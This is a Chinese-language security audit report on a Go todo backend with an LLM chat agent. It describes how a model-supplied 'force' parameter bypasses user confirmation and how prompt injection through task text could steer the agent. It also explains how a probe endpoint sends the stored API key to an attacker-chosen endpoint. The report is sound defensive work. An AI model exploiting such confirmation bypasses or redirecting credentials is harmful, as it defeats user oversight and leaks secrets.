# Todo 后端代码审计报告

- **项目**：`github.com/cn-maul/todo`（Go + SQLite + rosetta）
- **审计范围**：`cmd/todo`、`internal/*`（REST/SSE API、任务领域、聊天 Agent、设置与密钥、认证、存储与迁移）
- **不在范围**：`web/` 前端实现细节、部署拓扑、第三方依赖 CVE 扫描（本机未安装扫描器）
- **基线**：分支 `main`，提交 `a765eaf`（工作区干净）
- **审计日期**：2026-11-27
- **方法**：逐文件人工审阅 + `gofmt` / `go vet` / `go test` + 针对可疑路径编写临时复现测试（验证后已删除，未留在仓库）

风险等级：**高** = 违反明确安全约束或可直接造成敏感数据泄露；**中** = 需要特定条件但会造成数据/会话损坏或凭据暴露；**低** = 健壮性、契约一致性或加固项。

---

## 1. 结论摘要

整体工程质量较高：认证、SQL 参数化、事务与审计一致性、AES-256-GCM 密钥加密、SSRF 元数据地址防护（含连接时二次校验）、请求体限制、安全响应头、聊天单飞与待确认操作 TTL 等关键机制都已落地；没有发现未授权的远程代码执行、SQL 注入、路径穿越或认证绕过。

本次审计发现 **3 个需要优先修复的问题**：

| 编号 | 级别 | 问题 | 主要位置 |
|---|---|---|---|
| H-1 | 高 | Agent 工具信任模型传入的 `complete_task.force`，可绕过用户确认 | `internal/chat/tools.go:300-316` |
| H-2 | 中 | `probe/test` 会把已保存的 LLM Key 发往调用方指定的任意 Endpoint，且无审计 | `internal/settings/settings.go:574-607` |
| H-3 | 中 | 取消或内部错误会留下“有 tool_call、无 tool_result”的畸形历史，可能使会话永久不可用 | `internal/chat/agent.go:146-241` |

另有若干中低风险与加固项，见第 3、4 节。

---

## 2. 需要优先修复的问题

### H-1 模型可通过 `force` 绕过“带未完成子任务完成”的确认【高】

**位置**

- 工具参数解码与执行：`internal/chat/tools.go:300-316`
- 工具 schema（未声明 `force`）：`internal/chat/tools.go:78-83`
- 领域层确认规则：`internal/task/service.go:269-333`
- 项目承诺：`README.md:119`（“模型不能传 `force`”）

**现状**

`complete_task` 的参数结构体包含 `Force bool \`json:"force"\``，并直接传给 `tasks.Complete`：

```go
var in struct {
    Ref   string `json:"ref"`
    Force bool   `json:"force"`
}
...
item, err := t.svc.tasks.Complete(ctx, in.Ref, in.Force, "ai")
```

工具 schema 虽然写了 `"additionalProperties": false`，但服务端 `decodeArgs` 只做 `json.Unmarshal`，并不执行 JSON Schema 校验，因此模型输出 `{"ref":"T001","force":true}` 会被接受。`Complete` 在 `open > 0 && !force` 时才要求确认，于是 `force=true` 直接落库。

**复现（临时单测，已删除）**

创建一个含未完成子任务的任务后直接调用 `Turn.executeTool`：

- 参数 `{"ref":"T001"}` → `exec.Confirm != nil`（按预期要求确认）
- 参数 `{"ref":"T001","force":true}` → `exec.Confirm == nil`、`Result.OK == true`、任务状态变为 `done`

**影响**

- 用户确认机制对“带未完成子任务完成”完全失效，与 README 的明确承诺相反。
- 任务标题/详情会进入模型上下文；提示注入（或模型自行补参数）可让 Agent 在无确认的情况下把任务标记完成。
- 该操作在 API 层不可撤销（见 L-1：`done` 无 reopen 路径），会造成实际数据状态变更。

**修复建议**

1. 从工具参数结构体中删除 `Force`，Agent 路径固定调用 `Complete(..., false, "ai")`。
2. 确认后的执行改为使用服务端生成的参数（现有 `awaitConfirmation` 已经生成 `{"ref":...,"force":true}`），不要从模型原始参数中读取 `force`。
3. 对工具参数启用严格解码（`json.Decoder.DisallowUnknownFields()`），并校验必填字段；schema 只能用于提示模型，不能作为服务端信任边界。
4. 增加回归测试：模型给出 `force` 时必须仍返回确认请求。

---

### H-2 `probe/test` 可将已保存的 LLM API Key 发送到任意指定 Endpoint【中】

**位置**

- 凭据回填：`internal/settings/settings.go:574-607`（`credentials`）
- `Save` 复用旧 Key：`internal/settings/settings.go:343-360`
- HTTP 入口：`internal/httpapi/settings.go:59-109`
- 审计内容：`internal/settings/settings.go:393-394`

**现状**

`credentials()` 的规则是：只要请求里的 `api_key` 为空，就回填当前已保存（解密后）的 Key，**即使同时提供了不同的 `endpoint`**。`probe` 和 `test` 都走这条路径，并且这两个接口不写审计。`Save` 同样在 `api_key` 为空时沿用旧 Key；其审计详情只记录 provider/model，不记录 endpoint。

**复现（临时单测，已删除）**

1. 通过 `Save` 保存 Endpoint A 与 Key `sk-super-secret-stored-key`。
2. 调用 `Test(ProbeInput{Endpoint: <攻击者 HTTPS Endpoint>, Model: "m"})`，不传 API Key。
3. 攻击者 Endpoint 收到请求头：`Authorization: Bearer sk-super-secret-stored-key`。

**影响**

- 任何持有 API Token 的调用方（或借由前端 XSS 读取 `localStorage` Token 的攻击者）都能把 LLM Key 外带到自己控制的 HTTPS 服务器；`GET /settings/llm` 仍然只显示末 4 位，容易让人误以为 Key 不可导出。
- `probe/test` 的这条路径不写审计，比修改配置更隐蔽；`Save` 的审计也不记录 endpoint，无法从审计看出 Key 被导向了哪里。
- 虽然 Token 本身已是本应用的最高权限，但 LLM Key 是独立凭据，可能在其他系统复用，泄露影响超出本应用。

**修复建议**

1. 将 Key 与 Endpoint 的 origin（scheme + host + port）绑定：当请求 Endpoint 与已保存 Endpoint 的 origin 不一致时，强制要求显式提供 `api_key`，不允许回填保存的 Key。`Save` 路径同理。
2. 为 `probe` / `test` 增加审计（只记录 endpoint、是否复用了保存的 Key、结果状态，Key 打码），并把 endpoint 写入 `llm_settings_updated` 审计详情。
3. 如果确实需要“换 Endpoint 复用 Key”的便利，至少在 UI 上二次确认，并在审计中留痕。
4. 同步更新 `docs/api.md` 中 `"api_key": ""` 的示例说明。

---

### H-3 取消/内部错误会留下没有 tool result 的 tool_call，破坏会话历史【中】

**位置**

- Agent 主循环：`internal/chat/agent.go:146-160`（先持久化 assistant 消息）、`171-172`、`233-240`、`251`
- 确认执行路径：`internal/chat/agent.go:102-117`
- 错误路径：`toolFatal` `internal/chat/agent.go:681-692`、`internalError` `694-700`
- 历史重建：`internal/chat/agent.go:453-528`

**现状**

Agent 会先把带 `tool_calls` 的 assistant 消息落库，再逐个执行工具并把结果写回。但在以下路径中，会在“assistant 已落库”与“tool result 落库”之间提前返回：

- 用户点击停止 / 客户端断开，`t.ctx.Err() != nil` 在 `loop` 顶部或工具执行前触发 `cancelled()`；
- `executeTool` 返回内部错误，走 `toolFatal()`；
- `finishTool` 写库失败或 `Confirm` 中 `exec.Confirm != nil` 走 `internalError()` / `abortWithError()`。

这些路径都不会为该 assistant 消息中的 tool_call 补写 tool result。

**复现（临时单测，已删除）**

使用 mock LLM 返回一个 `create_task` 工具调用，在收到 `tool running` 事件时调用 `svc.Cancel(sessionID)`。随后检查会话历史：

```
role=user      content="建一个任务"
role=assistant content=""            (含 tool_call call_create_task)
ORPHAN tool call call_create_task has no result
```

**影响**

- OpenAI Chat Completions / Responses 与 Anthropic 都要求 assistant 的每个 `tool_call` 都有对应结果；下一次请求可能直接返回 400，会话从此无法继续。
- 正常停止（用户最常见的操作之一）和进程优雅退出（`Shutdown` 到期后取消请求）都可能触发。
- 现有测试 `TestAgentCreateAndDeleteConfirmation` 明确验证了“每个 tool_call 都有 result”这一不变量，但只覆盖成功路径。

**修复建议**

1. 在 `loop` / `Confirm` 的所有退出路径统一兜底：对当前 assistant 消息中尚未有结果的每个 `call.ID`，用 `persistContext()` 写入一条合成结果，例如
   `{"ok":false,"error":"cancelled","message":"用户已取消"}` 或 `{"ok":false,"error":"internal","message":"工具未执行"}`。
2. 或者在 `buildMessages()` 中做历史自愈：丢弃/补齐没有结果的 tool_call，保证发给上游的消息始终合法。
3. 注意 `awaitConfirmation` 已经会为“排在确认项之后的调用”写占位结果，但确认项本身和取消路径仍需要兜底。
4. 增加“取消发生在工具执行前/执行中”和“内部错误”两类回归测试。

---

## 3. 中低风险与契约问题

### M-1 限速未实现，但配置、文档和错误码已经暴露【低】

- `internal/config/config.go:41,57` 读取 `TODO_RATE_LIMIT_CHAT`，但全仓库没有任何限速逻辑；`.env.example:26` 也列出了该变量。
- `docs/api.md:254` 声明 `429 rate_limited` 与 `Retry-After`，`docs/api.md:258` 声明 `503 llm_rate_limited`；`docs/openapi.yaml:49` 也包含 429 响应，但服务端不会产生这些响应。
- 影响：公网部署时没有应用层节流；聊天接口会持续调用付费 LLM。32 字节 Token 本身难以暴力破解，因此风险主要是有 Token 时的成本/连接滥用。
- 建议：在 M5 前至少把未使用的配置/文档标记为“未实现”，或实现按 Token/会话的简单令牌桶并统一错误码。

### M-2 SSE 写操作没有超时，慢客户端会阻塞会话【低】

- `cmd/todo/main.go:103-109` 有意关闭了 `WriteTimeout`；`internal/httpapi/chat.go:202-249` 的 `Emit` / `ping` 直接写响应并 `Flush`，没有单次写超时。
- 如果客户端停止读取导致 TCP 发送缓冲填满，写操作会阻塞；handler 与心跳 goroutine 都会卡住，`Turn` 的会话单飞锁也无法释放，同一会话后续消息会一直 `409 chat_busy`，直到 TCP 层超时。
- 建议：使用 `http.NewResponseController(w).SetWriteDeadline(...)` 为每次事件/心跳设置写截止时间；或在写失败/超时时主动取消 `Turn`。

### M-3 `usage` SSE 事件未实现，但文档与前端都依赖【低】

- `docs/api.md:140` 与 `docs/openapi.yaml:865` 声明每次模型调用后发送 `usage` 事件；`web/src/pages/ChatPage.tsx:243` 也有对应处理并展示 token。
- 后端只把用量写入 `llm_usage`（`internal/chat/agent.go:154-159`），从未 `Emit("usage", ...)`。
- 影响：聊天页的 token 用量展示永远为空；API 契约不一致。
- 建议：在 `saveUsage` 成功后发送 `{"prompt_tokens":...,"completion_tokens":...}`，或在文档中移除该事件。

### M-4 确认策略覆盖不足，取消/编辑类工具无需确认【中低】

- 当前只有 `delete_task` 与“带未完成子任务完成”会要求确认（`internal/chat/tools.go:167-192, 300-322`）。
- `cancel_task`、`update_task`、`delete_subtask` 等会直接执行。结合任务文本可进入模型上下文，提示注入可造成批量取消/改写；而 `cancelled`/`done` 在 API 层没有 reopen 路径（见 L-1），后果不可逆。
- 建议：明确威胁模型；至少为 `cancel_task` 增加确认，或提供 reopen/undo；在文档中说明“任务内容是不可信输入”。

---

## 4. 低风险与加固建议

| 编号 | 问题 | 位置 | 建议 |
|---|---|---|---|
| L-1 | `done` / `cancelled` 任务无法重新打开；带未完成子任务完成后，剩余子任务因父任务只读而永久无法勾选 | `internal/task/service.go:228-246`；`internal/task/subtasks.go:115-117` | 增加 reopen 接口（或仅管理员/确认后），并考虑完成时对子任务的处理策略 |
| L-2 | 内部把数字 task id 当作 `ref` 交给 `Get`，而 `resolveTaskID` 对纯数字优先按 `seq` 解析；一旦 `seq` 与 `id` 分叉，可能返回错误任务（当前正常流程下二者同步，属潜在缺陷） | `internal/chat/tools.go:480,506,542`；`internal/task/service.go:661-689` | 增加明确的 `GetByID` 或使用 `T%03d` 形式的 ref |
| L-3 | 无端口 IPv6 Endpoint 规范化后变成非法 URL：`https://[::1]/v1` → `https://::1/v1` | `internal/settings/ssrf.go:109-118` | 无端口时也使用 `net.JoinHostPort`（或保留方括号），并补测试 |
| L-4 | 首次启动把 API Token 打印到 stderr，容器/systemd 环境会进入日志；与“日志不记录 Token”的表述不一致 | `cmd/todo/main.go:82-86` | 默认只写文件，Token 通过 `todo token` 显式获取；或明确提示会写入标准错误 |
| L-5 | SQLite `foreign_keys` / `busy_timeout` 通过连接级 PRAGMA 设置；连接被驱动重建后会丢失（`journal_mode` 是持久化的，另两项不是） | `internal/store/store.go:30-41` | 使用 modernc DSN 的 `_pragma=foreign_keys(1)&_pragma=busy_timeout(5000)` |
| L-6 | 聊天发消息没有幂等键，移动端超时重试会重复写入用户消息并可能重复触发工具写操作 | `internal/chat/service.go:152-201`；`docs/api.md:158` | 支持客户端 `request_id` 去重，或至少在文档强调重试风险 |
| L-7 | 已存在的 `token` / `secret.key` 文件权限不会被收紧（只在首次创建时设置 0600） | `internal/token/token.go:41-67`；`internal/secret/secret.go:51-84` | 读取时检查并 `chmod`，权限过宽时拒绝启动或告警 |
| L-8 | `todo backup` 的 `VACUUM INTO` 在目标已存在时失败；备份不包含 `secret.key`/`token`，只靠文档提醒 | `cmd/todo/main.go:158-186` | 支持覆盖/增量命名，并在输出中提示需同时备份 `secret.key` |
| L-9 | 超过 1 MiB 的请求体最终返回 400 `invalid JSON body` 而不是 413；JSON 解码允许未知字段与尾随数据 | `internal/httpapi/middleware.go:117-124`；`internal/httpapi/tasks.go:297-303` | 区分 `MaxBytesError` 返回 413；对工具/API 参数使用严格解码 |
| L-10 | `audit_logs`、`chat_messages`、`llm_usage`、`chat_sessions` 无保留期/清理策略，长期运行会无限增长 | `internal/store/migrations/0001_init.sql` | 增加保留策略或管理命令；对消息正文/推理块设置上限 |
| L-11 | 未设置 HSTS；`http.Server` 没有 `ReadTimeout`（SSE 场景下可理解，但认证请求体读取无总时限） | `internal/httpapi/middleware.go:102-115`；`cmd/todo/main.go:103-109` | 由反向代理补 HSTS；对非 SSE 路由设置读超时，或使用连接级限制 |
| L-12 | 敏感 GET 响应（`/settings/llm`、`/logs` 等）没有 `Cache-Control: no-store` | `internal/httpapi/handlers.go:121-125` | 对设置/日志/状态接口加 `no-store` |
| L-13 | `probe`/`test`/`settings` 的部分错误路径把 `context.DeadlineExceeded` 落到 500，而非 502/504 | `internal/httpapi/chat.go:140-178` | 统一上游超时映射 |
| L-14 | 未经认证的 `/health` 暴露版本号；属常见做法，但在公网可作为指纹信息 | `internal/httpapi/server.go:49`；`handlers.go:21-27` | 评估是否需要精简为 `{"status":"ok"}` |
| L-15 | 设置/聊天错误日志只记录 error，不记录请求参数；这是优点，但排查上游失败时可考虑记录脱敏后的 endpoint 与状态码 | `internal/httpapi/chat.go:92-95` | 保持 Key 脱敏的前提下补充上下文 |
| L-16 | `set_subtask_done` 等工具的布尔参数不是指针，字段缺失时零值 `false` 会被当成“取消勾选”执行 | `internal/chat/tools.go:494-522` | 与 H-1 一并改为严格必填校验 |

---

## 5. 做得好的地方（建议保持）

- **认证**：Bearer Token 使用 `subtle.ConstantTimeCompare`；Token 32 字节随机、文件 0600；`TODO_TOKEN` 管理时拒绝轮换；轮换后内存 Token 立即更新且响应 `no-store`。
- **密钥管理**：AES-256-GCM + 随机 nonce + 版本字节 + 固定 AAD；主密钥文件 0600；解密失败信息不泄露细节；`PublicConfig` 从不包含 Key。
- **SQL 与一致性**：全部参数化查询；任务写操作与审计日志在同一事务；迁移在事务中执行并记录版本；外键开启。
- **SSRF 防护**：校验 scheme/host/port/userinfo/query/fragment；拒绝元数据、链路本地、组播、保留地址；在**实际拨号时重新解析 IP**，防止 DNS rebinding；禁用环境代理；重定向禁止 https→http、跨源时移除 `Authorization`/`X-Api-Key` 等凭据头。私有网段与 loopback 的放行有测试覆盖，是明确的设计选择。
- **聊天安全**：会话单飞；待确认操作 10 分钟 TTL、单次使用、状态条件更新；工具调用先落库再执行；工具调用 ID 幂等；删除与带子任务完成需确认；历史按 token 预算裁剪。
- **HTTP 层**：1 MiB 请求体限制、CSP 与安全响应头、panic 恢复、请求 ID、结构化 JSON 日志、上游错误脱敏。
- **测试与 CI**：`gofmt` 无差异、`go vet` 干净、全部测试通过；CI 覆盖 Go 测试/构建、前端 lint/build、OpenAPI lint；仓库未跟踪 `data/`、Token、`secret.key`。

---

## 6. 验证记录

```text
$ gofmt -l cmd internal web/embed.go
（无输出）

$ go vet ./cmd/... ./internal/... ./web
（无输出）

$ go test ./cmd/... ./internal/... ./web
?   github.com/cn-maul/todo/cmd/todo            [no test files]
?   github.com/cn-maul/todo/internal/buildinfo  [no test files]
ok  github.com/cn-maul/todo/internal/chat
ok  github.com/cn-maul/todo/internal/config
ok  github.com/cn-maul/todo/internal/httpapi
?   github.com/cn-maul/todo/internal/secret     [no test files]
ok  github.com/cn-maul/todo/internal/settings
ok  github.com/cn-maul/todo/internal/store
ok  github.com/cn-maul/todo/internal/task
ok  github.com/cn-maul/todo/internal/token
?   github.com/cn-maul/todo/web                 [no test files]

$ git status --porcelain
（工作区干净）
```

- H-1 / H-2 / H-3 均通过临时测试实际复现，测试文件在验证后删除。
- `-race` 未执行（当前环境 `CGO_ENABLED=0`，`-race` 需要 cgo）；建议在 CI 增加 `CGO_ENABLED=1 go test -race ./internal/...`。
- 本机未安装 `govulncheck` / `staticcheck` / `gosec`；建议在 CI 增加 `govulncheck` 与 `staticcheck`，发布前对 `modernc.org/sqlite`、`rosetta` 做依赖 CVE 检查。

---

## 7. 建议修复顺序

1. **H-1**（改动小、直接消除确认绕过，补回归测试）。
2. **H-3**（统一补齐未执行工具的 result，保证会话不会卡死）。
3. **H-2**（Key 与 Endpoint origin 绑定，补审计）。
4. **M-1 / M-2**（公网部署前完成限速与 SSE 写超时）。
5. **M-3 / M-4**（补齐 `usage` 事件、明确确认策略）。
6. 其余低风险项按发布节奏处理。

---

*本报告基于静态审阅与本地测试，未对外部服务、真实 LLM 供应商或生产部署进行动态测试。*
